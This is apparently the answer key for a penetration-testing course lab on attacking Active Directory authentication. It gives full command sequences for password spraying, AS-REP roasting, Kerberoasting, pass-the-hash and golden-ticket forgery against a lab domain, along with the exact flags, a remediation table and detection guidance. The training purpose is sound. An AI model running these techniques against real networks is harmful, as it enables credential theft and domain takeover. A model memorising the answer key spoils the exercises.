# Answers: Attacking Active Directory Authentication

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 18 · Level 200 (OSCP)

Full worked solutions for `lab/README.md`. All commands run **inside the attacker container**
(`docker compose exec attacker bash`). The DC is `dc.corp.local` / `10.13.37.10`, realm `CORP.LOCAL`.
Flags below are the exact strings the provisioning script writes, so you can confirm your results.

> Spoiler warning — try every exercise before reading on.

---

## Exercise 1 — Recon: users and lockout policy

Enumerate users over SMB (RID cycling works from a null or low-priv session):

```bash
# RID brute with a guest/low-priv bind; --users also works once you have jdoe
netexec smb dc.corp.local -u '' -p '' --rid-brute 2000 | grep SidTypeUser
# or, with the jdoe credential from the module-17 handoff:
netexec smb dc.corp.local -u jdoe -p 'Autumn2024!' --users
```

Extract just the sAMAccountNames into `users.txt`:

```
jdoe
svc-legacy
svc-mssql
asmith
bwong
clee
dpatel
Administrator
Guest
krbtgt
```

Read the lockout policy — do this *before* spraying:

```bash
netexec smb dc.corp.local -u jdoe -p 'Autumn2024!' --pass-pol
```

Expected (abridged):

```
Account Lockout Threshold: 8
Reset Account Lockout Counter: 5 minute(s)
Account Lockout Duration: 5 minute(s)
Minimum password length: 6
```

**Safe budget:** threshold 8 → at most 7 attempts per account per 5-minute window. Spraying *one*
password across all users costs exactly **one** attempt per account, so a single spray per window is
comfortably safe.

**Dead end worth knowing:** hand-copying the user list from the README teaches nothing and misses
accounts a real domain hides from you. On Windows DCs RID cycling (or `--users` with any credential) is
how you build the list; practise it here.

---

## Exercise 2 — Password spraying

Spray the seasonal passwords one at a time across `users.txt`:

```bash
for p in 'Spring2024!' 'Summer2023$' 'Autumn2024!' 'Winter2024!' 'Welcome1'; do
  netexec smb dc.corp.local -u users.txt -p "$p" --continue-on-success
done
```

The hit:

```
SMB  10.13.37.10  445  DC  [+] corp.local\jdoe:Autumn2024! 
```

`jdoe` reused the autumn seasonal password. Read the Domain-Users share:

```bash
smbclient //dc.corp.local/profiles -U 'CORP\jdoe%Autumn2024!' -c 'get welcome.txt -'
```

```
PEN200-M18-SPRAY{domain_user_access_confirmed}
```

**Why spraying, not brute force:** with a threshold of 8, hammering one account with a wordlist would
lock `jdoe` after 8 guesses and raise a wall of 4625/4771 events on one account. One password across
many accounts stays at one attempt each and still catches every user who picked that password. The
decoy accounts (`asmith`, `bwong`, …) have random passwords and never hit — spraying only finds the
*weak* ones, which is exactly the point.

---

## Exercise 3 — AS-REP roasting

No credentials are strictly required — ask the KDC for an AS-REP for each candidate; it answers for any
account with pre-auth disabled:

```bash
impacket-GetNPUsers corp.local/ -usersfile users.txt -no-pass -dc-ip 10.13.37.10 -format hashcat
```

Only `svc-legacy` comes back (the rest return `KDC_ERR_PREAUTH_REQUIRED`). With a credential you can let
the DC find it for you and save the hash:

```bash
impacket-GetNPUsers corp.local/jdoe:'Autumn2024!' -request -dc-ip 10.13.37.10 \
    -format hashcat -outputfile asrep.hash
cat asrep.hash
# $krb5asrep$23$svc-legacy@CORP.LOCAL:a1b2...$<long blob>
```

`$krb5asrep$23$` → RC4 → **hashcat mode 18200**:

```bash
hashcat -m 18200 asrep.hash /lab/wordlist.txt --force
# svc-legacy ... : Welcome1
```

(`john --format=krb5asrep --wordlist=/lab/wordlist.txt asrep.hash` works too.)

Authenticate and read the share:

```bash
smbclient //dc.corp.local/legacy -U 'CORP\svc-legacy%Welcome1' -c 'get notes.txt -'
```

```
PEN200-M18-ASREP{preauth_was_disabled_for_this_user}
```

**Why it worked:** pre-authentication is the step where the client proves it knows the user's key
*before* the KDC returns the encrypted AS-REP. With *"Do not require preauthentication"* set on
`svc-legacy`, the KDC hands that encrypted blob to anyone who asks — turning the account's password
into an offline-crackable hash obtainable with zero credentials.

---

## Exercise 4 — Kerberoasting

Any domain credential can request service tickets for every SPN:

```bash
impacket-GetUserSPNs corp.local/jdoe:'Autumn2024!' -dc-ip 10.13.37.10 -request \
    -outputfile kerberoast.hash
cat kerberoast.hash
# $krb5tgs$23$*svc-mssql$CORP.LOCAL$MSSQLSvc/dc.corp.local:1433*$<blob>
```

`$krb5tgs$23$` → RC4 → **hashcat mode 13100**:

```bash
hashcat -m 13100 kerberoast.hash /lab/wordlist.txt --force
# svc-mssql ... : Summer2023$
```

Now the pivotal step — check what `svc-mssql` can do:

```bash
netexec ldap dc.corp.local -u svc-mssql -p 'Summer2023$' \
    --query "(sAMAccountName=svc-mssql)" "memberOf"
# or:
net rpc group members "Domain Admins" -U 'CORP\svc-mssql%Summer2023$' -S dc.corp.local
```

`svc-mssql` is a member of **Domain Admins**. Read its share, and note you now effectively own the DC:

```bash
smbclient //dc.corp.local/db -U 'CORP\svc-mssql%Summer2023$' -c 'get connection.txt -'
```

```
PEN200-M18-KERB{spn_ticket_cracked_offline}
```

**Why it worked / lesson:** issuing a TGS for any SPN to any authenticated user is normal Kerberos; the
ticket is encrypted with the service account's own key, so it is offline-crackable. Service accounts
are the prize because their passwords are rarely rotated and — as here — frequently over-privileged. A
service account in Domain Admins means one cracked ticket ends the engagement.

---

## Exercise 5 — Pass-the-hash, overpass-the-hash, pass-the-ticket

You cracked the password, but prove you never needed it. First get `svc-mssql`'s **NT hash**. Because it
is a Domain Admin, DCSync it (the authoritative method); you can also derive it locally from the
plaintext:

```bash
# Authoritative: pull it from the DC
impacket-secretsdump corp.local/svc-mssql:'Summer2023$'@dc.corp.local -just-dc-user svc-mssql
# ... svc-mssql:<RID>:aad3b435b51404eeaad3b435b51404ee:<NTHASH>:::

# Local derivation (NT hash = MD4 of UTF-16LE password):
python3 -c 'import hashlib;print(hashlib.new("md4","Summer2023$".encode("utf-16-le")).hexdigest())'
```

Set `NT=<the 32-hex NT hash>` in your shell.

**(1) Pass-the-hash** — authenticate over NTLM with the hash, no password:

```bash
netexec smb dc.corp.local -u svc-mssql -H "$NT" --shares
smbclient //dc.corp.local/db -U 'CORP\svc-mssql' --pw-nt-hash -c 'get connection.txt -' <<<"$NT"
# -> PEN200-M18-KERB{spn_ticket_cracked_offline}
```

**(2) Overpass-the-hash → pass-the-ticket** — turn the hash into a Kerberos TGT, then use the ticket:

```bash
impacket-getTGT corp.local/svc-mssql -hashes ":$NT" -dc-ip 10.13.37.10
export KRB5CCNAME=svc-mssql.ccache
klist                                   # confirm a TGT for svc-mssql@CORP.LOCAL
smbclient //dc.corp.local/db -k -c 'get connection.txt -'
# -> PEN200-M18-KERB{spn_ticket_cracked_offline}  (again, via Kerberos this time)
```

**Protocol difference:** pass-the-hash speaks **NTLM** — the NT hash computes the challenge response
directly. Overpass-the-hash uses the hash to request a Kerberos **TGT**, after which every call is
normal Kerberos (`-k`); pass-the-ticket is simply reusing that `.ccache`. The Kerberos path reaches
Kerberos-only services and blends into legitimate 4768/4769 traffic, whereas PtH lights up NTLM logons.

**Dead end worth knowing:** `-hashes` wants `LMhash:NThash`. With no LM hash you must keep the leading
colon (`:$NT`); passing the plaintext there, or dropping the colon, fails silently.

---

## Exercise 6 — Capstone: golden ticket to the vault

`svc-mssql` is a Domain Admin, so you can read the domain's master Kerberos key, **krbtgt**, and forge
tickets for anyone.

Dump krbtgt and get the domain SID:

```bash
impacket-secretsdump corp.local/svc-mssql:'Summer2023$'@dc.corp.local -just-dc-user krbtgt
# krbtgt:502:aad3b435...:<KRBTGT_NTHASH>:::

impacket-lookupsid corp.local/svc-mssql:'Summer2023$'@dc.corp.local 2>/dev/null | grep "Domain SID"
# Domain SID is: S-1-5-21-1111111111-2222222222-3333333333   (unique to your build)
```

Forge a golden ticket for a principal that does not even exist, then use it:

```bash
impacket-ticketer -nthash <KRBTGT_NTHASH> \
    -domain-sid S-1-5-21-1111111111-2222222222-3333333333 \
    -domain corp.local goldenuser
export KRB5CCNAME=goldenuser.ccache
smbclient //dc.corp.local/vault -k -c 'get flag.txt -'
```

```
PEN200-M18-GOLDEN{krbtgt_forged_the_whole_domain}
```

The vault is restricted to Domain Admins, yet `goldenuser` does not exist in the directory — access is
granted purely because the forged ticket's PAC carries the Domain Admins SID (512) and is signed with
the real krbtgt key, which the DC trusts implicitly.

**If Samba rejects the invented principal**, forge against a real one with the well-known admin RID and
retry the `smbclient` step:

```bash
impacket-ticketer -nthash <KRBTGT_NTHASH> -domain-sid <SID> -domain corp.local \
    -user-id 500 Administrator
export KRB5CCNAME=Administrator.ccache
smbclient //dc.corp.local/vault -k -c 'get flag.txt -'
```

### Findings & fixes writeup (model answer)

| Finding | Root cause | Fix (and content.md reference) |
|---------|-----------|--------------------------------|
| `jdoe` cracked by spraying | Weak, reused seasonal password | Enforce long passphrases / ban seasonal patterns; alert on 4625/4771 bursts across accounts from one host |
| `svc-legacy` AS-REP roastable | *Do not require preauth* set | Remove the flag; it is almost never needed. Watch 4768 with Pre-Auth Type 0 |
| `svc-mssql` Kerberoasted | SPN on an account with a weak, static password | Use a **gMSA** (auto-rotating 120-char password) or a 25+ char passphrase; enforce **AES**, disable RC4; honeytoken SPN monitored via 4769 enc-type 0x17 |
| `svc-mssql` over-privileged | Service account in **Domain Admins** | Least privilege — service accounts should never be Tier-0; this one finding ended the engagement |
| Golden ticket possible | krbtgt key recoverable after DA | Protect Tier-0; rotate krbtgt **twice**; Protected Users / Credential Guard; alert on anomalously long TGT lifetimes |

---

## Self-check quiz

1. What is the single root vulnerability that makes AS-REP roasting, Kerberoasting and pass-the-hash
   all possible, and why is it so damaging?
2. In the Kerberos flow, which key encrypts (a) the TGT, (b) a service ticket (TGS), and (c) the
   AS-REP's user data? Map each to the attack that abuses it.
3. Why can AS-REP roasting succeed with *no* domain credentials, while Kerberoasting needs at least one
   valid credential?
4. You must test 1 password against 400 users under a lockout threshold of 5. Describe your spraying
   plan and the one enumeration step you do first.
5. A roast hash begins `$krb5tgs$18$`. What encryption type is that, what does it imply for cracking,
   and what configuration produced it?
6. Distinguish pass-the-hash, overpass-the-hash and pass-the-ticket by *what you hold* and *which
   protocol you speak*.
7. What exactly does a golden ticket forge, which key is required, and why is it a post-compromise
   (persistence) technique rather than an initial-access one?
8. Which Windows Security event IDs would a SOC correlate to catch (a) a password spray and (b) a
   Kerberoast, and what is a honeytoken SPN's role?

### Answers

1. The **unsalted NT hash** (`MD4(UTF-16LE(password))`) underpins both NTLM responses and Kerberos key
   derivation. Because it has no salt and no iteration, any captured hash/ticket is crackable at full
   GPU speed if the password is weak, and the hash itself can be replayed over NTLM — so password
   strength is the master control for the whole module.
2. (a) TGT → **krbtgt** account's key → *golden ticket*. (b) TGS → the **target service account's** key
   → *Kerberoasting* (crack) and *silver ticket* (forge). (c) AS-REP user data → the **requesting
   user's** key → *AS-REP roasting*.
3. AS-REP roasting abuses accounts with pre-authentication **disabled**: the KDC returns the
   user-key-encrypted AS-REP to anyone, so no proof of identity is needed. Kerberoasting requests a TGS
   via **TGS-REQ**, which requires presenting a valid **TGT** first — so you must already be an
   authenticated user.
4. First enumerate the **lockout policy** (and build the user list). With a threshold of 5, do **one
   password across all 400 users per lockout window** (one attempt per account), wait out the reset
   window before the next password — never more than ~4 attempts per account per window to stay clear
   of lockout.
5. `18` = **AES256-HMAC-SHA1**. Cracking is far slower than RC4 (`23`), so triage RC4 targets first.
   It was produced by the service account having AES enabled / RC4 disabled — the recommended
   hardening, which is exactly why it frustrates roasting.
6. **Pass-the-hash:** you hold an **NT hash**, you speak **NTLM**. **Overpass-the-hash:** you hold a
   hash, you convert it to a **Kerberos TGT** and then speak **Kerberos**. **Pass-the-ticket:** you
   hold an existing **ticket** (`.ccache`/`.kirbi`) and replay it over **Kerberos**. None needs the
   plaintext.
7. A golden ticket forges a **TGT**, using the **krbtgt account's key**. Because the TGT is encrypted
   with krbtgt and every service trusts tickets derived from it, you can impersonate anyone domain-wide.
   You need the krbtgt hash, which is only obtainable after compromising the DC — hence it is
   persistence / post-Domain-Admin, not an entry vector.
8. (a) Spray → **4625** (NTLM logon failure) and/or **4771** (Kerberos pre-auth failed) across many
   accounts from one source in a short window, followed by a **4624** success. (b) Kerberoast → a burst
   of **4769** (service-ticket requests) with encryption type **0x17** (RC4) from one host. A
   **honeytoken SPN** is a decoy service account no one uses; any 4769 for it is almost certainly an
   attacker roasting, giving a very high-fidelity alert.
